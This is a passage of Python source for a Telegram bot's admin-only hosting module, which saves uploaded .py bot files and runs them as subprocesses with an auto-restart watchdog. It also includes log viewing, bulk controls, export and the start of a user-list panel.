    with _HOSTED_BOTS_LOCK:
        _host_id_counter[0] += 1
        return f"BOT_{_host_id_counter[0]:06d}"

# ── Persistence ───────────────────────────────────────────────────────────────
def _save_host_db():
    try:
        rows = {}
        with _HOSTED_BOTS_LOCK:
            for bid, info in _HOSTED_BOTS.items():
                rows[bid] = {
                    'name'     : info.get('name', ''),
                    'file_path': info.get('file_path', ''),
                    'file_name': info.get('file_name', ''),
                    'log_path' : info.get('log_path', ''),
                    'added_at' : info.get('added_at_ts', 0),
                    'restarts' : info.get('restarts', 0),
                    'autostart': info.get('autostart', True),
                }
        with open(_HOST_DB_FILE, 'w') as f:
            _json.dump(rows, f, indent=2)
    except Exception:
        pass

def _load_host_db():
    if not os.path.exists(_HOST_DB_FILE):
        return
    try:
        with open(_HOST_DB_FILE, 'r') as f:
            rows = _json.load(f)
        with _HOSTED_BOTS_LOCK:
            for bid, row in rows.items():
                fp = row.get('file_path', '')
                if fp and os.path.exists(fp):
                    _HOSTED_BOTS[bid] = {
                        'name'          : row.get('name', bid),
                        'file_path'     : fp,
                        'file_name'     : row.get('file_name', os.path.basename(fp)),
                        'log_path'      : row.get('log_path', fp + '.log'),
                        'process'       : None,
                        'status'        : 'stopped',
                        'added_at'      : datetime.fromtimestamp(row.get('added_at', 0)),
                        'added_at_ts'   : row.get('added_at', 0),
                        'error'         : 'Loaded from disk',
                        'pid'           : None,
                        'restarts'      : row.get('restarts', 0),
                        'autostart'     : row.get('autostart', True),
                        'watchdog_thread': None,
                        'stop_event'    : threading.Event(),
                        'paused_event'  : threading.Event(),
                    }
        nums = [int(b.split('_')[1]) for b in rows
                if b.startswith('BOT_') and b.split('_')[1].isdigit()]
        if nums:
            _host_id_counter[0] = max(nums)
        print(f"[HOST] Loaded {len(rows)} bots from disk.")
    except Exception as e:
        print(f"[HOST] Warning: could not load bot DB: {e}")

_load_host_db()

# ── Per-bot INDESTRUCTIBLE watchdog (runs in its OWN daemon thread) ───────────
def _bot_watchdog_thread(bot_id: str):
    """
    Fully isolated daemon thread per hosted bot.
    - NEVER stops unless stop_event is set (/selfhost stop or bot removed)
    - Instant restart on any crash — zero delay
    - Only tiny delay (max 3s) on ultra-rapid crash loop (>10 fast fails)
    - Every exception caught — this thread CANNOT crash or stop unexpectedly
    - subprocess isolates hosted bot — its errors NEVER affect senju
    """
    fail_count     = 0
    total_restarts = 0
    last_spawn_ts  = 0.0

    with _HOSTED_BOTS_LOCK:
        info      = _HOSTED_BOTS.get(bot_id, {})
        stop_ev   = info.get('stop_event',   threading.Event())
        paused_ev = info.get('paused_event', threading.Event())

    print(f"[HOST-WD] Started watchdog for {bot_id}")

    while not stop_ev.is_set():
        try:
            # Pause support
            if paused_ev.is_set():
                stop_ev.wait(timeout=0.5)
                continue

            # Get latest info
            with _HOSTED_BOTS_LOCK:
                if bot_id not in _HOSTED_BOTS:
                    break
                info = _HOSTED_BOTS[bot_id]
                file_path = info.get('file_path', '')
                log_path  = info.get('log_path', file_path + '.log')
                if info.get('status') == 'removed':
                    break

            if not file_path or not os.path.exists(file_path):
                with _HOSTED_BOTS_LOCK:
                    if bot_id in _HOSTED_BOTS:
                        _HOSTED_BOTS[bot_id]['status'] = 'error'
                        _HOSTED_BOTS[bot_id]['error']  = 'File not found on disk'
                stop_ev.wait(timeout=3)
                continue

            # Rapid-crash throttle — only kicks in after 10 fast crashes
            now       = time.time()
            alive_for = now - last_spawn_ts if last_spawn_ts else 999
            if alive_for < 5:
                fail_count += 1
            else:
                fail_count = max(0, fail_count - 2)

            if fail_count > 10:
                backoff = min(fail_count - 10, 3)
                stop_ev.wait(timeout=backoff)
                if stop_ev.is_set():
                    break

            # Spawn subprocess
            total_restarts += 1
            last_spawn_ts   = time.time()

            try:
                log_fd = open(log_path, 'a', encoding='utf-8', errors='replace', buffering=1)
                log_fd.write(
                    f"\n{'='*50}\n[WD] Spawn #{total_restarts} {bot_id} @ {datetime.now()}\n{'='*50}\n"
                )
            except Exception:
                log_fd = _subprocess.DEVNULL

            try:
                proc = _subprocess.Popen(
                    [sys.executable, '-u', file_path],
                    stdout=log_fd, stderr=log_fd,
                    cwd=os.path.dirname(file_path),
                    env={**os.environ, 'PYTHONUNBUFFERED': '1'},
                    start_new_session=True,
                    close_fds=True,
                )
            except Exception as se:
                with _HOSTED_BOTS_LOCK:
                    if bot_id in _HOSTED_BOTS:
                        _HOSTED_BOTS[bot_id].update({
                            'status': 'error', 'error': f'Spawn fail: {se}',
                            'process': None, 'pid': None,
                        })
                stop_ev.wait(timeout=2)
                continue

            with _HOSTED_BOTS_LOCK:
                if bot_id in _HOSTED_BOTS:
                    _HOSTED_BOTS[bot_id].update({
                        'process': proc, 'pid': proc.pid,
                        'status': 'running', 'error': '',
                        'restarts': total_restarts - 1,
                    })
            print(f"[HOST-WD] {bot_id} PID={proc.pid} spawn#{total_restarts}")

            # Poll loop
            while True:
                if stop_ev.is_set():
                    try:
                        proc.terminate()
                        proc.wait(timeout=2)
                        if proc.poll() is None:
                            proc.kill()
                    except Exception:
                        pass
                    break

                if paused_ev.is_set():
                    try:
                        proc.terminate()
                        proc.wait(timeout=2)
                        if proc.poll() is None:
                            proc.kill()
                    except Exception:
                        pass
                    with _HOSTED_BOTS_LOCK:
                        if bot_id in _HOSTED_BOTS:
                            _HOSTED_BOTS[bot_id].update({
                                'status': 'paused', 'process': None, 'pid': None
                            })
                    while paused_ev.is_set() and not stop_ev.is_set():
                        stop_ev.wait(timeout=0.5)
                    break  # respawn after unpause

                rc = proc.poll()
                if rc is not None:
                    break

                stop_ev.wait(timeout=1)

            if stop_ev.is_set():
                break

            # Check if it was manually stopped
            with _HOSTED_BOTS_LOCK:
                st = _HOSTED_BOTS.get(bot_id, {}).get('status', 'removed')
                if st in ('stopping', 'removed', 'stopped'):
                    if bot_id in _HOSTED_BOTS:
                        _HOSTED_BOTS[bot_id].update({
                            'status': 'stopped', 'process': None, 'pid': None
                        })
                    break

            # Unexpected exit — mark restarting (watchdog will instantly respawn)
            rc = proc.poll()
            with _HOSTED_BOTS_LOCK:
                if bot_id in _HOSTED_BOTS:
                    _HOSTED_BOTS[bot_id].update({
                        'status'  : 'restarting',
                        'error'   : f'rc={rc} auto-restart#{total_restarts}',
                        'process' : None, 'pid': None,
                        'restarts': total_restarts,
                    })
            _save_host_db()
            # No sleep — instant respawn (throttle handles rapid loops)

        except Exception as loop_err:
            print(f"[HOST-WD] Loop error {bot_id}: {loop_err}")
            with _HOSTED_BOTS_LOCK:
                if bot_id in _HOSTED_BOTS:
                    _HOSTED_BOTS[bot_id]['error'] = f"WD: {loop_err}"
            stop_ev.wait(timeout=0.5)

    # Cleanup on exit
    with _HOSTED_BOTS_LOCK:
        if bot_id in _HOSTED_BOTS:
            st = _HOSTED_BOTS[bot_id].get('status', '')
            if st not in ('removed', 'stopped'):
                _HOSTED_BOTS[bot_id]['status'] = 'stopped'
            _HOSTED_BOTS[bot_id].update({'process': None, 'pid': None})
    print(f"[HOST-WD] Watchdog exited for {bot_id}")

def _start_bot_watchdog_thread(bot_id: str):
    with _HOSTED_BOTS_LOCK:
        if bot_id not in _HOSTED_BOTS:
            return
        if not _HOSTED_BOTS[bot_id].get('stop_event'):
            _HOSTED_BOTS[bot_id]['stop_event']   = threading.Event()
        if not _HOSTED_BOTS[bot_id].get('paused_event'):
            _HOSTED_BOTS[bot_id]['paused_event'] = threading.Event()
        _HOSTED_BOTS[bot_id]['stop_event'].clear()

    t = threading.Thread(
        target=_bot_watchdog_thread, args=(bot_id,),
        daemon=True, name=f"HostWD-{bot_id}",
    )
    t.start()
    with _HOSTED_BOTS_LOCK:
        if bot_id in _HOSTED_BOTS:
            _HOSTED_BOTS[bot_id]['watchdog_thread'] = t

def _host_autostart_all():
    """Auto-resume all autostart bots on senju startup."""
    with _HOSTED_BOTS_LOCK:
        ids = [bid for bid, info in _HOSTED_BOTS.items()
               if info.get('autostart', True) and os.path.exists(info.get('file_path', ''))]
    for bid in ids:
        with _HOSTED_BOTS_LOCK:
            if bid in _HOSTED_BOTS:
                _HOSTED_BOTS[bid]['status'] = 'starting'
                _HOSTED_BOTS[bid]['error']  = ''
        _start_bot_watchdog_thread(bid)
        print(f"[HOST] Auto-resumed {bid}")

# ── Public API ─────────────────────────────────────────────────────────────────
async def host_add_bot(file_bytes: bytes, original_name: str, bot_name: str) -> tuple[bool, str]:
    bot_id    = _next_host_id()
    safe_name = _re.sub(r'[^\w\-.]', '_', original_name)
    dest_dir  = os.path.join(_HOST_DIR, bot_id)
    os.makedirs(dest_dir, exist_ok=True)
    file_path = os.path.join(dest_dir, safe_name)

    with open(file_path, 'wb') as f:
        f.write(file_bytes)

    now = datetime.now()
    with _HOSTED_BOTS_LOCK:
        _HOSTED_BOTS[bot_id] = {
            'name': bot_name or safe_name,
            'file_path': file_path, 'file_name': safe_name,
            'process': None, 'status': 'starting',
            'added_at': now, 'added_at_ts': now.timestamp(),
            'error': '', 'pid': None, 'restarts': 0,
            'log_path': file_path + '.log', 'autostart': True,
            'stop_event': threading.Event(), 'paused_event': threading.Event(),
            'watchdog_thread': None,
        }
    _save_host_db()
    _start_bot_watchdog_thread(bot_id)
    return True, bot_id

async def host_stop_bot(bot_id: str) -> tuple[bool, str]:
    with _HOSTED_BOTS_LOCK:
        if bot_id not in _HOSTED_BOTS:
            return False, "Bot not found."
        name    = _HOSTED_BOTS[bot_id]['name']
        stop_ev = _HOSTED_BOTS[bot_id].get('stop_event')
        proc    = _HOSTED_BOTS[bot_id].get('process')
        _HOSTED_BOTS[bot_id]['status']    = 'stopping'
        _HOSTED_BOTS[bot_id]['autostart'] = False

    if stop_ev:
        stop_ev.set()
    if proc:
        try:
            proc.terminate()
            proc.wait(timeout=2)
            if proc.poll() is None:
                proc.kill()
        except Exception:
            pass

    with _HOSTED_BOTS_LOCK:
        if bot_id in _HOSTED_BOTS:
            _HOSTED_BOTS[bot_id].update({'status': 'stopped', 'process': None, 'pid': None})
    _save_host_db()
    return True, f"Bot `{name}` stopped."

async def host_start_bot(bot_id: str) -> tuple[bool, str]:
    with _HOSTED_BOTS_LOCK:
        if bot_id not in _HOSTED_BOTS:
            return False, "Bot not found."
        if _HOSTED_BOTS[bot_id]['status'] == 'running':
            return False, "Already running."
        name = _HOSTED_BOTS[bot_id]['name']
        ev   = _HOSTED_BOTS[bot_id].get('stop_event')
        if ev:
            ev.clear()
        else:
            _HOSTED_BOTS[bot_id]['stop_event']   = threading.Event()
        if not _HOSTED_BOTS[bot_id].get('paused_event'):
            _HOSTED_BOTS[bot_id]['paused_event'] = threading.Event()
        _HOSTED_BOTS[bot_id]['status']    = 'starting'
        _HOSTED_BOTS[bot_id]['error']     = ''
        _HOSTED_BOTS[bot_id]['autostart'] = True

    _save_host_db()
    _start_bot_watchdog_thread(bot_id)
    return True, f"Bot `{name}` started."

async def host_restart_bot(bot_id: str) -> tuple[bool, str]:
    with _HOSTED_BOTS_LOCK:
        if bot_id not in _HOSTED_BOTS:
            return False, "Bot not found."
        name = _HOSTED_BOTS[bot_id]['name']
    await host_stop_bot(bot_id)
    await asyncio.sleep(0.5)
    ok, msg = await host_start_bot(bot_id)
    return ok, f"Bot `{name}` restarted."

async def host_remove_bot(bot_id: str) -> tuple[bool, str]:
    with _HOSTED_BOTS_LOCK:
        if bot_id not in _HOSTED_BOTS:
            return False, "Bot not found."
        name     = _HOSTED_BOTS[bot_id]['name']
        fp       = _HOSTED_BOTS[bot_id]['file_path']
        dest_dir = os.path.dirname(fp)
        stop_ev  = _HOSTED_BOTS[bot_id].get('stop_event')
        proc     = _HOSTED_BOTS[bot_id].get('process')
        _HOSTED_BOTS[bot_id]['status'] = 'removed'

    if stop_ev:
        stop_ev.set()
    if proc:
        try:
            proc.terminate()
            proc.wait(timeout=2)
            if proc.poll() is None:
                proc.kill()
        except Exception:
            pass

    await asyncio.sleep(0.3)
    with _HOSTED_BOTS_LOCK:
        _HOSTED_BOTS.pop(bot_id, None)
    try:
        _shutil.rmtree(dest_dir, ignore_errors=True)
    except Exception:
        pass
    _save_host_db()
    return True, f"Bot `{name}` removed."

def host_get_log(bot_id: str, nlines: int = 50) -> str:
    with _HOSTED_BOTS_LOCK:
        info = dict(_HOSTED_BOTS.get(bot_id) or {})
    if not info:
        return "Bot not found."
    log_path = info.get('log_path', '')
    if not log_path or not os.path.exists(log_path):
        return "No log file yet."
    try:
        with open(log_path, 'r', encoding='utf-8', errors='replace') as f:
            lines = f.readlines()
        return ''.join(lines[-nlines:]) or "(empty)"
    except Exception as e:
        return f"Cannot read log: {e}"

def host_stats() -> dict:
    with _HOSTED_BOTS_LOCK:
        bots = list(_HOSTED_BOTS.values())
    return {
        'total'   : len(bots),
        'running' : sum(1 for b in bots if b['status'] == 'running'),
        'stopped' : sum(1 for b in bots if b['status'] == 'stopped'),
        'error'   : sum(1 for b in bots if b['status'] == 'error'),
        'starting': sum(1 for b in bots if b['status'] in ('starting', 'restarting')),
        'restarts': sum(b.get('restarts', 0) for b in bots),
    }

def _hst_icon(status: str) -> str:
    return {
        'running': '🟢', 'stopped': '🔴', 'error': '❌',
        'starting': '🟡', 'restarting': '🔄', 'stopping': '🟠',
        'paused': '⏸', 'removed': '🗑',
    }.get(status, '⚪')

def _build_host_panel(page: int = 0) -> tuple[str, list]:
    st = host_stats()
    with _HOSTED_BOTS_LOCK:
        bot_ids = list(_HOSTED_BOTS.keys())

    PER   = 10
    total = len(bot_ids)
    pages = max(1, (total + PER - 1) // PER)
    page  = max(0, min(page, pages - 1))
    chunk = bot_ids[page * PER: (page + 1) * PER]

    txt = (
        f"╔══════════════════════════════╗\n"
        f"║  🖥  BOT HOSTING v4 — 24/7\n"
        f"╚══════════════════════════════╝\n"
        f"──────────────────────────\n"
        f"🟢 Running   : `{st['running']:,}`\n"
        f"🔴 Stopped   : `{st['stopped']:,}`\n"
        f"❌ Errors    : `{st['error']:,}`\n"
        f"🔄 Starting  : `{st['starting']:,}`\n"
        f"📊 Total     : `{total:,}`  |  ♾️ Unlimited\n"
        f"🔁 Restarts  : `{st['restarts']:,}` (all-time)\n"
        f"──────────────────────────\n"
        f"📄 Page {page + 1}/{pages}\n"
    )

    btns = []
    for bid in chunk:
        with _HOSTED_BOTS_LOCK:
            info = dict(_HOSTED_BOTS.get(bid) or {})
        if not info:
            continue
        icon  = _hst_icon(info.get('status', ''))
        label = f"{icon} {info.get('name', '?')[:18]}"
        btns.append([
            InlineKeyboardButton(label,  callback_data=f"HINFO_{bid}"),
            InlineKeyboardButton("▶",   callback_data=f"HSTART_{bid}"),
            InlineKeyboardButton("⏹",   callback_data=f"HSTOP_{bid}"),
            InlineKeyboardButton("🔄",  callback_data=f"HRES_{bid}"),
            InlineKeyboardButton("🗑",  callback_data=f"HDEL_{bid}"),
        ])

    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton("⬅️ Prev", callback_data=f"HPAGE_{page-1}"))
    nav.append(InlineKeyboardButton(f"📄{page+1}/{pages}", callback_data=f"HPAGE_{page}"))
    if page < pages - 1:
        nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"HPAGE_{page+1}"))
    if nav:
        btns.append(nav)

    btns += [
        [InlineKeyboardButton("➕ Upload & Host Bot",  callback_data='HOST_UPLOAD'),
         InlineKeyboardButton("📊 Stats",              callback_data='HOST_STATS')],
        [InlineKeyboardButton("▶️ Start All",           callback_data='HOST_STARTALL'),
         InlineKeyboardButton("⏹ Stop All",            callback_data='HOST_STOPALL')],
        [InlineKeyboardButton("🔄 Restart All",         callback_data='HOST_RESTARTALL'),
         InlineKeyboardButton("🗑 Remove Dead",         callback_data='HOST_CLEANDEAD')],
        [InlineKeyboardButton("📋 Export List",         callback_data='HOST_EXPORT'),
         InlineKeyboardButton("🔃 Refresh",             callback_data=f"HPAGE_{page}")],
        [InlineKeyboardButton("« Back to Menu",         callback_data='BACK_MENU')],
    ]
    return txt, btns

def _build_bot_info_panel(bot_id: str) -> tuple[str, list]:
    with _HOSTED_BOTS_LOCK:
        info = dict(_HOSTED_BOTS.get(bot_id) or {})
    if not info:
        return "Bot not found.", [[InlineKeyboardButton("« Back", callback_data='TOOL_HOSTING')]]

    added   = info.get('added_at', datetime.now())
    age     = datetime.now() - added
    age_s   = f"{age.days}d {age.seconds//3600}h {(age.seconds%3600)//60}m"
    pid_l   = f"\n🔢 PID      : `{info['pid']}`" if info.get('pid') else ""
    err_l   = f"\n❌ Last err : `{str(info.get('error',''))[:120]}`" if info.get('error') else ""
    wdt     = info.get('watchdog_thread')
    wd_ok   = wdt is not None and wdt.is_alive()

    txt = (
        f"╔══════════════════════════╗\n║  🤖  BOT INFO\n╚══════════════════════════╝\n"
        f"──────────────────────────\n"
        f"📛 Name     : `{info.get('name','?')}`\n"
        f"📄 File     : `{info.get('file_name','?')}`\n"
        f"📊 Status   : `{info.get('status','?').upper()}`\n"
        f"⏰ Age      : `{age_s}`\n"
        f"🔁 Restarts : `{info.get('restarts', 0)}`\n"
        f"👁 Watchdog : `{'ALIVE' if wd_ok else 'DEAD (restart to fix)'}`"
        f"{pid_l}{err_l}"
    )
    btns = [
        [InlineKeyboardButton("▶️ Start",    callback_data=f"HSTART_{bot_id}"),
         InlineKeyboardButton("⏹ Stop",     callback_data=f"HSTOP_{bot_id}"),
         InlineKeyboardButton("🔄 Restart", callback_data=f"HRES_{bot_id}")],
        [InlineKeyboardButton("📄 View Log", callback_data=f"HLOG_{bot_id}"),
         InlineKeyboardButton("📥 Dl Log",  callback_data=f"HLOGDL_{bot_id}"),
         InlineKeyboardButton("🗑 Remove",  callback_data=f"HDEL_{bot_id}")],
        [InlineKeyboardButton("« Back",      callback_data='TOOL_HOSTING')],
    ]
    return txt, btns

# ── Main hosting button handler ───────────────────────────────────────────────
async def _handle_host_button(query, uid: int, data: str, context) -> bool:
    if not (data == 'TOOL_HOSTING' or
            data.startswith('HOST_') or data.startswith('HPAGE_') or
            data.startswith('HINFO_') or data.startswith('HSTART_') or
            data.startswith('HSTOP_') or data.startswith('HRES_') or
            data.startswith('HDEL_') or data.startswith('HLOG_') or
            data.startswith('HLOGCL_') or data.startswith('HLOGDL_')):
        return False

    if not is_admin(uid):
        await query.message.edit_text(
            f"🔒 *Bot Hosting — Admin Only*\n{DIV}\nContact {FEEDBACK_TAG}",
            parse_mode='Markdown')
        return True

    async def _refresh(pg=None):
        if pg is None:
            pg = context.user_data.get('host_page', 0)
        t, b = _build_host_panel(pg)
        try:
            await query.message.edit_text(t, reply_markup=InlineKeyboardMarkup(b),
                                           parse_mode='Markdown')
        except Exception:
            pass

    # Main panel
    if data in ('TOOL_HOSTING', 'HOST_PANEL'):
        await _refresh(context.user_data.get('host_page', 0))
        return True

    # Pagination
    if data.startswith('HPAGE_'):
        pg = int(data[6:])
        context.user_data['host_page'] = pg
        await _refresh(pg)
        return True

    # Upload prompt
    if data == 'HOST_UPLOAD':
        context.user_data['wait_host_upload'] = True
        context.user_data['wait_host_name_step'] = False
        context.user_data.pop('host_pending_bytes', None)
        context.user_data.pop('host_pending_fname', None)
        btns = [[InlineKeyboardButton("« Cancel", callback_data='TOOL_HOSTING')]]
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  ➕  UPLOAD BOT FILE\n╚══════════════════════════╝\n"
            f"──────────────────────────\n"
            f"📤 *Send your `.py` Telegram bot file now.*\n\n"
            f"✅ Any Python bot file works\n"
            f"✅ Auto-restarts on crash\n"
            f"✅ Unlimited bots at once\n"
            f"✅ Logs saved automatically\n\n"
            f"_Upload the .py file as a document (not as message text)._",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
        return True

    # Stats
    if data == 'HOST_STATS':
        st = host_stats()
        with _HOSTED_BOTS_LOCK:
            bots = list(_HOSTED_BOTS.values())
        st_icon = _hst_icon
        lines_txt = "\n".join(
            f"  {st_icon(b.get('status',''))} `{b.get('name','?')[:25]}` — {b.get('status','?')}"
            for b in bots[:50]
        ) or "  (no bots hosted yet)"
        txt = (
            f"╔══════════════════════════╗\n║  📊  HOSTING STATS\n╚══════════════════════════╝\n"
            f"──────────────────────────\n"
            f"🟢 Running : `{st['running']:,}`\n"
            f"🔴 Stopped : `{st['stopped']:,}`\n"
            f"❌ Errors  : `{st['error']:,}`\n"
            f"🟡 Starting: `{st['starting']:,}`\n"
            f"📊 Total   : `{st['total']:,}`\n"
            f"🔄 Restarts: `{st['restarts']:,}`\n"
            f"──────────────────────────\n"
            f"*Bot list (first 50):*\n{lines_txt}"
        )
        btns = [[InlineKeyboardButton("« Back", callback_data='TOOL_HOSTING')]]
        try:
            await query.message.edit_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                           parse_mode='Markdown')
        except Exception:
            await query.message.reply_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                            parse_mode='Markdown')
        return True

    # Bot info
    if data.startswith('HINFO_'):
        bid = data[6:]
        txt, btns = _build_bot_info_panel(bid)
        try:
            await query.message.edit_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                           parse_mode='Markdown')
        except Exception:
            pass
        return True

    # View log
    if data.startswith('HLOG_'):
        bid  = data[5:]
        log  = host_get_log(bid, nlines=40)
        with _HOSTED_BOTS_LOCK:
            name = _HOSTED_BOTS.get(bid, {}).get('name', bid)
        short = log[-3500:] if len(log) > 3500 else log
        txt = f"╔═══════════════╗\n║ 📄 LOG — {name[:14]}\n╚═══════════════╝\n```\n{short}\n```"
        btns = [
            [InlineKeyboardButton("🔃 Refresh",    callback_data=f"HLOG_{bid}"),
             InlineKeyboardButton("🗑 Clear Log",  callback_data=f"HLOGCL_{bid}")],
            [InlineKeyboardButton("📥 Download",   callback_data=f"HLOGDL_{bid}")],
            [InlineKeyboardButton("« Back",        callback_data=f"HINFO_{bid}")],
        ]
        try:
            await query.message.edit_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                           parse_mode='Markdown')
        except Exception:
            await query.message.reply_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                            parse_mode='Markdown')
        return True

    # Clear log
    if data.startswith('HLOGCL_'):
        bid = data[7:]
        with _HOSTED_BOTS_LOCK:
            lp = _HOSTED_BOTS.get(bid, {}).get('log_path', '')
        if lp:
            try: open(lp, 'w').close()
            except: pass
        await query.answer("✅ Log cleared.", show_alert=False)
        return True

    # Download log
    if data.startswith('HLOGDL_'):
        bid  = data[7:]
        log  = host_get_log(bid, nlines=5000)
        with _HOSTED_BOTS_LOCK:
            name = _HOSTED_BOTS.get(bid, {}).get('name', bid)
        f_obj = io.BytesIO(log.encode('utf-8', errors='replace'))
        f_obj.name = f"LOG_{name[:20]}_{bid}.txt"
        try:
            await query.message.reply_document(
                document=f_obj,
                caption=f"📄 *Log — {name}*\n`{len(log.splitlines())}` lines",
                parse_mode='Markdown')
        except Exception:
            pass
        return True

    # Start one
    if data.startswith('HSTART_'):
        bid = data[7:]
        ok, msg = await host_start_bot(bid)
        await query.answer(msg[:200], show_alert=True)
        await _refresh()
        return True

    # Stop one
    if data.startswith('HSTOP_'):
        bid = data[6:]
        ok, msg = await host_stop_bot(bid)
        await query.answer(msg[:200], show_alert=True)
        await _refresh()
        return True

    # Restart one
    if data.startswith('HRES_'):
        bid = data[5:]
        ok, msg = await host_restart_bot(bid)
        await query.answer(msg[:200], show_alert=True)
        await _refresh()
        return True

    # Delete one
    if data.startswith('HDEL_'):
        bid = data[5:]
        ok, msg = await host_remove_bot(bid)
        await query.answer(msg[:200], show_alert=True)
        await _refresh()
        return True

    # Start all stopped/errored
    if data == 'HOST_STARTALL':
        with _HOSTED_BOTS_LOCK:
            candidates = [bid for bid, b in _HOSTED_BOTS.items()
                          if b['status'] in ('stopped', 'error')]
        cnt = 0
        for bid in candidates:
            ok, _ = await host_start_bot(bid)
            if ok: cnt += 1
        await query.answer(f"▶️ Started {cnt} bots.", show_alert=True)
        await _refresh()
        return True

    # Stop all
    if data == 'HOST_STOPALL':
        with _HOSTED_BOTS_LOCK:
            running = [bid for bid, b in _HOSTED_BOTS.items() if b['status'] == 'running']
        cnt = 0
        for bid in running:
            ok, _ = await host_stop_bot(bid)
            if ok: cnt += 1
        await query.answer(f"⏹ Stopped {cnt} bots.", show_alert=True)
        await _refresh()
        return True

    # Restart all
    if data == 'HOST_RESTARTALL':
        with _HOSTED_BOTS_LOCK:
            all_ids = list(_HOSTED_BOTS.keys())
        cnt = 0
        for bid in all_ids:
            ok, _ = await host_restart_bot(bid)
            if ok: cnt += 1
        await query.answer(f"🔄 Restarted {cnt} bots.", show_alert=True)
        await _refresh()
        return True

    # Remove all dead
    if data == 'HOST_CLEANDEAD':
        with _HOSTED_BOTS_LOCK:
            dead = [bid for bid, b in _HOSTED_BOTS.items()
                    if b['status'] in ('stopped', 'error')]
        for bid in dead:
            await host_remove_bot(bid)
        await query.answer(f"🗑 Removed {len(dead)} dead bots.", show_alert=True)
        await _refresh()
        return True

    # Export list
    if data == 'HOST_EXPORT':
        with _HOSTED_BOTS_LOCK:
            bots = dict(_HOSTED_BOTS)
        SEP  = "=" * 60
        rows = [SEP, "  SENJU — HOSTED BOTS EXPORT",
                f"  Total : {len(bots)}",
                f"  Date  : {datetime.now().strftime('%Y-%m-%d %H:%M')}",
                SEP + "\n"]
        for bid, info in bots.items():
            added = info.get('added_at', datetime.now())
            age   = datetime.now() - added
            rows.append(
                f"ID      : {bid}\n"
                f"Name    : {info.get('name','?')}\n"
                f"File    : {info.get('file_name','?')}\n"
                f"Status  : {info.get('status','?').upper()}\n"
                f"PID     : {info.get('pid','N/A')}\n"
                f"Age     : {age.days}d {age.seconds//3600}h\n"
                f"Restarts: {info.get('restarts',0)}\n"
                f"Error   : {info.get('error','') or 'None'}\n"
                + "-" * 40
            )
        f_obj = io.BytesIO("\n".join(rows).encode())
        f_obj.name = f"HOSTING_EXPORT_{len(bots)}.txt"
        try:
            await query.message.reply_document(
                document=f_obj,
                caption=f"📋 *Bot Hosting Export*\n`{len(bots)}` total bots",
                parse_mode='Markdown')
        except Exception:
            pass
        return True

    return False

# ── Handle uploaded .py file ──────────────────────────────────────────────────
async def _handle_host_file_upload(update, context, uid: int) -> bool:
    """Called from handle_document when wait_host_upload is True."""
    if not context.user_data.get('wait_host_upload'):
        return False
    if not is_admin(uid):
        context.user_data['wait_host_upload'] = False
        return False

    doc = update.message.document
    if not doc:
        return False

    fname = doc.file_name or "bot.py"
    if not fname.lower().endswith('.py'):
        await update.message.reply_text(
            f"❌ *Only `.py` files supported!*\n"
            f"You sent: `{fname}`\n\n"
            f"Please send your Python bot file.",
            parse_mode='Markdown')
        return True

    await update.message.reply_text(
        f"⏳ *Downloading `{fname}`...*\n_({doc.file_size:,} bytes)_",
        parse_mode='Markdown')

    try:
        tg_file    = await context.bot.get_file(doc.file_id)
        file_bytes = bytes(await tg_file.download_as_bytearray())
    except Exception as e:
        await update.message.reply_text(
            f"❌ *Download failed:* `{e}`\nPlease try again.",
            parse_mode='Markdown')
        context.user_data['wait_host_upload'] = False
        return True

    context.user_data['wait_host_upload']   = False
    context.user_data['host_pending_bytes'] = file_bytes
    context.user_data['host_pending_fname'] = fname
    context.user_data['wait_host_name_step'] = True

    btns = [
        [InlineKeyboardButton(f"📄 Use: {fname[:22]}", callback_data='HNAME_AUTO')],
        [InlineKeyboardButton("« Cancel",              callback_data='TOOL_HOSTING')],
    ]
    await update.message.reply_text(
        f"✅ *File received!*\n"
        f"📄 `{fname}` — `{len(file_bytes):,}` bytes\n\n"
        f"📝 Send a *display name* for this bot:\n"
        f"_(e.g. `My MLBB Bot`, `Search Bot 2`)_\n\n"
        f"Or tap the button to use the filename.",
        reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
    return True

# ── Handle name text input after upload ──────────────────────────────────────
async def _handle_host_text_input(update, context, uid: int) -> bool:
    """Handle bot name input after .py upload."""
    if not context.user_data.get('wait_host_name_step'):
        return False
    if not is_admin(uid):
        context.user_data['wait_host_name_step'] = False
        return False

    bot_name   = update.message.text.strip()[:40]
    file_bytes = context.user_data.pop('host_pending_bytes', None)
    fname      = context.user_data.pop('host_pending_fname', 'bot.py')
    context.user_data['wait_host_name_step'] = False

    if not file_bytes:
        await update.message.reply_text(
            "❌ File data was lost. Please upload again.",
            parse_mode='Markdown')
        return True

    msg = await update.message.reply_text(
        f"⏳ *Starting bot `{bot_name}`...*", parse_mode='Markdown')

    ok, bot_id = await host_add_bot(file_bytes, fname, bot_name)

    if ok:
        page = context.user_data.get('host_page', 0)
        txt, btns = _build_host_panel(page)
        try:
            await msg.edit_text(
                f"✅ *Bot hosted!*\n"
                f"📛 Name : `{bot_name}`\n"
                f"🆔 ID   : `{bot_id}`\n"
                f"📄 File : `{fname}`\n"
                f"🟢 *Starting subprocess now...*",
                parse_mode='Markdown')
        except Exception:
            pass
        await update.message.reply_text(
            txt, reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
    else:
        await msg.edit_text(f"❌ Failed: {bot_id}")

    return True

# ╔══════════════════════════════════════════════════════════════╗
# ║           USER INFO & KEY LIST PANEL — ADMIN ONLY           ║
# ╚══════════════════════════════════════════════════════════════╝

def _build_user_list_panel(page: int = 0) -> tuple[str, list]:
    users = list(VERIFIED_USERS.items())
    PER   = 10
    total = len(users)
    pages = max(1, (total + PER - 1) // PER)
    page  = max(0, min(page, pages - 1))
    chunk = users[page * PER : (page + 1) * PER]

    txt = (
        f"╔══════════════════════════╗\n║  👥  ACTIVE USERS\n╚══════════════════════════╝\n"
        f"──────────────────────────\n"
        f"👥 Total Active : `{total}`\n"
        f"📄 Page {page+1}/{pages}\n"
        f"──────────────────────────\n"
    )
    for i, (u_id, info) in enumerate(chunk, page * PER + 1):
